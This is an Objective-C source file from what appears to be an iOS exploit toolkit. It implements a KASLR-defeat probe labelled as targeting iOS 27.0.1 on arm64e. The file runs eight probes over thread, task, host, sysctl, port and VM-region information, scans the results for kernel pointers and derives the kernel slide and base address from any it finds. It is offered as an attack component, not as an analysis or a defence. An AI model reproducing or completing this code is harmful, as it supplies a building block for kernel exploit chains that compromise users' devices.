#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <mach/mach_time.h>
#import <mach/mach_port.h>
#import <mach/thread_info.h>
#import <mach/thread_act.h>
#import <mach/task_info.h>
#import <mach/host_info.h>
#import <mach/vm_map.h>
#import <mach/exception_types.h>
#import <mach/mach_traps.h>
#import <pthread.h>
#import <signal.h>
#import <sys/sysctl.h>
#include "crash_guard.h"
// libproc.h not in iOS SDK — declare needed symbols
#define PROC_PIDLISTTHREADS    6
#define PROC_PIDTHREADINFO     5
#define PROC_PIDTASKINFO       4

struct proc_threadinfo {
    uint64_t pth_user_time;
    uint64_t pth_system_time;
    int32_t  pth_cpu_usage;
    int32_t  pth_policy;
    int32_t  pth_run_state;
    int32_t  pth_flags;
    int32_t  pth_sleep_time;
    int32_t  pth_curpri;
    int32_t  pth_priority;
    int32_t  pth_maxpriority;
    char     pth_name[64];
};

struct proc_taskinfo {
    uint64_t pti_virtual_size;
    uint64_t pti_resident_size;
    uint64_t pti_total_user;
    uint64_t pti_total_system;
    uint64_t pti_threads_user;
    uint64_t pti_threads_system;
    int32_t  pti_policy;
    int32_t  pti_faults;
    int32_t  pti_pageins;
    int32_t  pti_cow_faults;
    int32_t  pti_messages_sent;
    int32_t  pti_messages_received;
    int32_t  pti_syscalls_mach;
    int32_t  pti_syscalls_unix;
    int32_t  pti_csw;
    int32_t  pti_threadnum;
    int32_t  pti_numrunning;
    int32_t  pti_priority;
};

extern int proc_pidinfo(int pid, int flavor, uint64_t arg,
                         void *buffer, int buffersize);
#include "mach_exception_leak.h"
#include "sptm_compat.h"

#define MLOG(r, fmt, ...) do { \
    SPTM_LOG("[MEXC] " fmt, ##__VA_ARGS__); \
    if ((r)->logbuf_len < MEXC_LOG_SIZE - 1) { \
        int _n = snprintf((r)->logbuf + (r)->logbuf_len, \
                          MEXC_LOG_SIZE - (size_t)(r)->logbuf_len, \
                          "[MEXC] " fmt "\n", ##__VA_ARGS__); \
        if (_n > 0) { \
            int _avail = (int)(MEXC_LOG_SIZE - 1 - (size_t)(r)->logbuf_len); \
            (r)->logbuf_len += (_n < _avail) ? _n : _avail; \
        } \
    } \
} while (0)

static bool is_kptr(uint64_t val) {
    return (val & 0xFFFFFFF000000000ULL) == 0xFFFFFFF000000000ULL &&
           val > 0xFFFFFFF007000000ULL && val < 0xFFFFFFF800000000ULL;
}

static bool try_extract_slide(mach_exc_kaslr_result_t *r, uint64_t val,
                              const char *src) {
    uint64_t slide = val - 0xFFFFFFF007004000ULL;
    if (slide > 0 && slide < 0x100000000ULL && (slide & 0x3FFF) == 0) {
        MLOG(r, "★ KASLR via %s: ptr=0x%llx slide=0x%llx",
             src, (unsigned long long)val, (unsigned long long)slide);
        r->kernel_slide = slide;
        r->kernel_base = 0xFFFFFFF007004000ULL + slide;
        r->leaked_ptr = val;
        strlcpy(r->source, src, sizeof(r->source));
        r->success = true;
        return true;
    }
    if (is_kptr(val)) {
        MLOG(r, "★ kernel ptr via %s: 0x%llx (non-text, using as heap ref)",
             src, (unsigned long long)val);
        r->leaked_ptr = val;
        strlcpy(r->source, src, sizeof(r->source));
        r->success = true;
        return true;
    }
    return false;
}

static bool scan_bytes_for_kptr(mach_exc_kaslr_result_t *r,
                                const void *buf, size_t len,
                                const char *label) {
    const uint8_t *p = (const uint8_t *)buf;
    for (size_t i = 0; i + 7 < len; i += 4) {
        uint64_t val;
        memcpy(&val, p + i, 8);
        if (try_extract_slide(r, val, label)) return true;
    }
    return false;
}

#pragma mark - Probe 1: Mach Exception Message (DISABLED — deliberate-fault crashes on 27.x)

static bool probe_mach_exception(mach_exc_kaslr_result_t *r) {
    MLOG(r, "[1] mach exception msg probe — SKIPPED (deliberate-fault crashes on 27.x, kptrs scrubbed anyway)");
    r->probes_run++;
    r->probes_failed++;
    return false;
}

#pragma mark - Probe 2: thread_info(THREAD_IDENTIFIER_INFO)

static bool probe_thread_identifier(mach_exc_kaslr_result_t *r) {
    MLOG(r, "[2] thread_info(THREAD_IDENTIFIER_INFO)...");
    r->probes_run++;

    thread_act_array_t threads = NULL;
    mach_msg_type_number_t thread_count = 0;
    kern_return_t kr = task_threads(mach_task_self(), &threads, &thread_count);
    if (kr != KERN_SUCCESS) {
        MLOG(r, "task_threads failed: 0x%x", kr);
        r->probes_failed++;
        return false;
    }

    MLOG(r, "scanning %u threads for THREAD_IDENTIFIER_INFO...", thread_count);

    for (mach_msg_type_number_t i = 0; i < thread_count; i++) {
        thread_identifier_info_data_t id_info = {};
        mach_msg_type_number_t cnt = THREAD_IDENTIFIER_INFO_COUNT;
        kr = thread_info(threads[i], THREAD_IDENTIFIER_INFO,
                         (thread_info_t)&id_info, &cnt);
        if (kr == KERN_SUCCESS) {
            MLOG(r, "  thread[%u]: handle=0x%llx id=0x%llx dispatch=0x%llx",
                 i,
                 (unsigned long long)id_info.thread_handle,
                 (unsigned long long)id_info.thread_id,
                 (unsigned long long)id_info.dispatch_qaddr);

            if (try_extract_slide(r, id_info.thread_handle, "thread_handle")) goto done;
            if (try_extract_slide(r, id_info.thread_id, "thread_id")) goto done;
        }
    }

    for (mach_msg_type_number_t i = 0; i < thread_count; i++) {
        struct thread_extended_info ext = {};
        mach_msg_type_number_t cnt = THREAD_EXTENDED_INFO_COUNT;
        kr = thread_info(threads[i], THREAD_EXTENDED_INFO,
                         (thread_info_t)&ext, &cnt);
        if (kr == KERN_SUCCESS) {
            if (scan_bytes_for_kptr(r, &ext, sizeof(ext), "thread_ext_info"))
                goto done;
        }
    }

    MLOG(r, "[2] no kernel pointers in thread info");
    for (mach_msg_type_number_t i = 0; i < thread_count; i++)
        mach_port_deallocate(mach_task_self(), threads[i]);
    vm_deallocate(mach_task_self(), (vm_address_t)threads,
                  thread_count * sizeof(*threads));
    return false;

done:
    for (mach_msg_type_number_t i = 0; i < thread_count; i++)
        mach_port_deallocate(mach_task_self(), threads[i]);
    vm_deallocate(mach_task_self(), (vm_address_t)threads,
                  thread_count * sizeof(*threads));
    return true;
}

#pragma mark - Probe 3: proc_pidinfo (PROC_PIDTHREADINFO)

static bool probe_proc_pidinfo(mach_exc_kaslr_result_t *r) {
    MLOG(r, "[3] proc_pidinfo thread scan...");
    r->probes_run++;

    pid_t pid = getpid();

    uint64_t tids[256];
    int tid_bytes = proc_pidinfo(pid, PROC_PIDLISTTHREADS, 0,
                                  tids, sizeof(tids));
    if (tid_bytes <= 0) {
        MLOG(r, "PROC_PIDLISTTHREADS failed");
        r->probes_failed++;
        return false;
    }

    int nthreads = tid_bytes / (int)sizeof(uint64_t);
    MLOG(r, "proc_pidinfo: %d threads", nthreads);

    for (int i = 0; i < nthreads && i < 64; i++) {
        struct proc_threadinfo pti = {};
        int sz = proc_pidinfo(pid, PROC_PIDTHREADINFO, tids[i],
                               &pti, sizeof(pti));
        if (sz > 0) {
            if (i < 4) {
                MLOG(r, "  tid=0x%llx user=0x%llx sys=0x%llx addr=0x%llx",
                     (unsigned long long)tids[i],
                     (unsigned long long)pti.pth_user_time,
                     (unsigned long long)pti.pth_system_time,
                     (unsigned long long)pti.pth_curpri);
            }
            if (scan_bytes_for_kptr(r, &pti, (size_t)sz, "proc_threadinfo"))
                return true;
        }
    }

    struct proc_taskinfo task_info = {};
    int tsz = proc_pidinfo(pid, PROC_PIDTASKINFO, 0,
                            &task_info, sizeof(task_info));
    if (tsz > 0) {
        if (scan_bytes_for_kptr(r, &task_info, (size_t)tsz, "proc_taskinfo"))
            return true;
    }

    MLOG(r, "[3] no kernel pointers in proc_pidinfo");
    return false;
}

#pragma mark - Probe 4: task_info extended flavors

static bool probe_task_info_extended(mach_exc_kaslr_result_t *r) {
    MLOG(r, "[4] task_info extended flavors...");
    r->probes_run++;

    mach_port_t task = mach_task_self();

    struct { int flavor; const char *name; mach_msg_type_number_t max_cnt; } flavors[] = {
        { TASK_BASIC_INFO_64,          "BASIC64",      TASK_BASIC_INFO_64_COUNT },
        { TASK_EVENTS_INFO,            "EVENTS",       TASK_EVENTS_INFO_COUNT },
        { TASK_THREAD_TIMES_INFO,      "THREAD_TIMES", TASK_THREAD_TIMES_INFO_COUNT },
        { TASK_ABSOLUTETIME_INFO,      "ABSTIME",      TASK_ABSOLUTETIME_INFO_COUNT },
        { TASK_VM_INFO,                "VM_INFO",      TASK_VM_INFO_COUNT },
        { TASK_EXTMOD_INFO,            "EXTMOD",       TASK_EXTMOD_INFO_COUNT },
        { TASK_FLAGS_INFO,             "FLAGS",        TASK_FLAGS_INFO_COUNT },
    };

    natural_t info_buf[256];

    for (int i = 0; i < (int)(sizeof(flavors)/sizeof(flavors[0])); i++) {
        memset(info_buf, 0, sizeof(info_buf));
        mach_msg_type_number_t cnt = flavors[i].max_cnt;
        if (cnt > 256) cnt = 256;

        kern_return_t kr = task_info(task, flavors[i].flavor,
                                      (task_info_t)info_buf, &cnt);
        if (kr == KERN_SUCCESS && cnt > 0) {
            size_t byte_len = cnt * sizeof(natural_t);
            if (scan_bytes_for_kptr(r, info_buf, byte_len, flavors[i].name)) {
                MLOG(r, "[4] leak in task_info(%s)", flavors[i].name);
                return true;
            }
        }
    }

    MLOG(r, "[4] no kernel pointers in task_info flavors");
    return false;
}

#pragma mark - Probe 5: host_info / host_statistics

static bool probe_host_info(mach_exc_kaslr_result_t *r) {
    MLOG(r, "[5] host_info / host_statistics...");
    r->probes_run++;

    mach_port_t host = mach_host_self();
    natural_t buf[256];

    struct { int flavor; const char *name; mach_msg_type_number_t cnt; } flavors[] = {
        { HOST_BASIC_INFO,        "HOST_BASIC",      HOST_BASIC_INFO_COUNT },
        { HOST_VM_INFO64,         "VM_INFO64",       HOST_VM_INFO64_COUNT },
        { HOST_CPU_LOAD_INFO,     "CPU_LOAD",        HOST_CPU_LOAD_INFO_COUNT },
    };

    for (int i = 0; i < (int)(sizeof(flavors)/sizeof(flavors[0])); i++) {
        memset(buf, 0, sizeof(buf));
        mach_msg_type_number_t cnt = flavors[i].cnt;
        if (cnt > 256) cnt = 256;

        kern_return_t kr = host_info(host, flavors[i].flavor,
                                      (host_info_t)buf, &cnt);
        if (kr == KERN_SUCCESS && cnt > 0) {
            if (scan_bytes_for_kptr(r, buf, cnt * sizeof(natural_t), flavors[i].name)) {
                MLOG(r, "[5] leak in host_info(%s)", flavors[i].name);
                return true;
            }
        }
    }

    memset(buf, 0, sizeof(buf));
    mach_msg_type_number_t cnt = HOST_VM_INFO64_COUNT;
    kern_return_t kr = host_statistics64(host, HOST_VM_INFO64, (host_info64_t)buf, &cnt);
    if (kr == KERN_SUCCESS && cnt > 0) {
        if (scan_bytes_for_kptr(r, buf, cnt * sizeof(natural_t), "host_stats64")) {
            MLOG(r, "[5] leak in host_statistics64");
            return true;
        }
    }

    MLOG(r, "[5] no kernel pointers in host_info");
    return false;
}

#pragma mark - Probe 6: sysctl kern.proc / kern.procargs

static bool probe_sysctl(mach_exc_kaslr_result_t *r) {
    MLOG(r, "[6] sysctl info leak scan...");
    r->probes_run++;

    pid_t pid = getpid();

    int mib_proc[] = { CTL_KERN, KERN_PROC, KERN_PROC_PID, pid };
    struct kinfo_proc kp = {};
    size_t kp_size = sizeof(kp);

    if (sysctl(mib_proc, 4, &kp, &kp_size, NULL, 0) == 0) {
        if (scan_bytes_for_kptr(r, &kp, kp_size, "kinfo_proc")) {
            MLOG(r, "[6] leak in kinfo_proc");
            return true;
        }
    }

    uint8_t args_buf[4096];
    int mib_args[] = { CTL_KERN, KERN_PROCARGS2, pid };
    size_t args_size = sizeof(args_buf);
    if (sysctl(mib_args, 3, args_buf, &args_size, NULL, 0) == 0) {
        if (scan_bytes_for_kptr(r, args_buf, args_size, "procargs2")) {
            MLOG(r, "[6] leak in KERN_PROCARGS2");
            return true;
        }
    }

    int mib_all[] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL };
    size_t all_size = 0;
    if (sysctl(mib_all, 3, NULL, &all_size, NULL, 0) == 0 && all_size > 0) {
        if (all_size > 1024 * 1024) all_size = 1024 * 1024;
        void *all_buf = malloc(all_size);
        if (all_buf) {
            if (sysctl(mib_all, 3, all_buf, &all_size, NULL, 0) == 0) {
                size_t scan_len = all_size < 65536 ? all_size : 65536;
                if (scan_bytes_for_kptr(r, all_buf, scan_len, "kern.proc.all")) {
                    MLOG(r, "[6] leak in KERN_PROC_ALL");
                    free(all_buf);
                    return true;
                }
            }
            free(all_buf);
        }
    }

    MLOG(r, "[6] no kernel pointers in sysctl");
    return false;
}

#pragma mark - Probe 7: mach_port_get_context

static bool probe_port_context(mach_exc_kaslr_result_t *r) {
    MLOG(r, "[7] mach_port_get_context scan...");
    r->probes_run++;

    mach_port_t task = mach_task_self();
    mach_port_name_array_t names = NULL;
    mach_msg_type_number_t names_cnt = 0;
    mach_port_type_array_t types = NULL;
    mach_msg_type_number_t types_cnt = 0;

    kern_return_t kr = mach_port_names(task, &names, &names_cnt, &types, &types_cnt);
    if (kr != KERN_SUCCESS) {
        r->probes_failed++;
        return false;
    }

    MLOG(r, "scanning %u ports for context leaks...", names_cnt);

    int found = 0;
    for (mach_msg_type_number_t i = 0; i < names_cnt && !found; i++) {
        mach_port_context_t ctx = 0;
        kr = mach_port_get_context(task, names[i], &ctx);
        if (kr == KERN_SUCCESS && ctx != 0) {
            if (try_extract_slide(r, (uint64_t)ctx, "port_context")) {
                MLOG(r, "  port=0x%x context=0x%llx",
                     names[i], (unsigned long long)ctx);
                found = 1;
            }
        }
    }

    for (mach_msg_type_number_t i = 0; i < names_cnt && !found; i++) {
        if (!(types[i] & MACH_PORT_TYPE_SEND)) continue;

        mach_port_status_t status;
        mach_msg_type_number_t scnt = MACH_PORT_RECEIVE_STATUS_COUNT;
        kr = mach_port_get_attributes(task, names[i],
                                       MACH_PORT_RECEIVE_STATUS,
                                       (mach_port_info_t)&status, &scnt);
        if (kr == KERN_SUCCESS) {
            if (scan_bytes_for_kptr(r, &status, sizeof(status), "port_status")) {
                MLOG(r, "  port=0x%x has kernel ptr in status", names[i]);
                found = 1;
            }
        }
    }

    vm_deallocate(task, (vm_address_t)names, names_cnt * sizeof(*names));
    vm_deallocate(task, (vm_address_t)types, types_cnt * sizeof(*types));

    if (!found) MLOG(r, "[7] no kernel pointers in port contexts");
    return found != 0;
}

#pragma mark - Probe 8: vm_region_recurse

static bool probe_vm_region(mach_exc_kaslr_result_t *r) {
    MLOG(r, "[8] vm_region_recurse info leak scan...");
    r->probes_run++;

    mach_port_t task = mach_task_self();
    uint64_t addr = 0;
    int regions_scanned = 0;

    while (addr < 0x200000000ULL && regions_scanned < 512) {
        uint64_t size = 0;
        uint32_t depth = 0;
        vm_region_submap_info_data_64_t info;
        mach_msg_type_number_t cnt = VM_REGION_SUBMAP_INFO_COUNT_64;

        vm_address_t addr32 = (vm_address_t)addr;
        vm_size_t size32 = 0;
        kern_return_t kr = vm_region_recurse_64(task, &addr32, &size32, &depth,
                                                 (vm_region_recurse_info_64_t)&info, &cnt);
        addr = addr32;
        size = size32;
        if (kr != KERN_SUCCESS) break;

        if (scan_bytes_for_kptr(r, &info, sizeof(info), "vm_region")) {
            MLOG(r, "[8] leak in vm_region at addr=0x%llx", (unsigned long long)addr);
            return true;
        }

        regions_scanned++;
        addr += size;
    }

    MLOG(r, "[8] scanned %d regions, no kernel pointers", regions_scanned);
    return false;
}

#pragma mark - Master Probe

bool kaslr_probe_mach_exception(mach_exc_kaslr_result_t *r) {
    memset(r, 0, sizeof(*r));

    MLOG(r, "╔═══════════════════════════════════════════╗");
    MLOG(r, "║  Mach Exception + Info Leak KASLR Probe   ║");
    MLOG(r, "║  Target: iOS 27.0.1 / arm64e              ║");
    MLOG(r, "╚═══════════════════════════════════════════╝");

    struct { const char *name; bool (*fn)(mach_exc_kaslr_result_t *); } mx_probes[] = {
        {"mach_exception",    probe_mach_exception},
        {"thread_identifier", probe_thread_identifier},
        {"proc_pidinfo",      probe_proc_pidinfo},
        {"task_info_ext",     probe_task_info_extended},
        {"host_info",         probe_host_info},
        {"sysctl",            probe_sysctl},
        {"port_context",      probe_port_context},
        {"vm_region",         probe_vm_region},
    };
    int nmx = sizeof(mx_probes) / sizeof(mx_probes[0]);
    for (int i = 0; i < nmx; i++) {
        __block bool hit = false;
        const char *pname = mx_probes[i].name;
        bool (*pfn)(mach_exc_kaslr_result_t *) = mx_probes[i].fn;
        guard_result_t gr = guarded_run(pname, 3000, ^{
            hit = pfn(r);
            return hit;
        });
        if (gr.timed_out) {
            MLOG(r, "  %s: TIMEOUT (3s)", pname);
            r->probes_run++; r->probes_failed++;
        } else if (gr.crashed) {
            MLOG(r, "  %s: CAUGHT signal %d", pname, gr.signal_caught);
            r->probes_run++; r->probes_failed++;
        } else if (hit) {
            return true;
        }
    }

    MLOG(r, "all %d probes failed (%d errors) — KASLR not defeated",
         r->probes_run, r->probes_failed);
    return false;
}
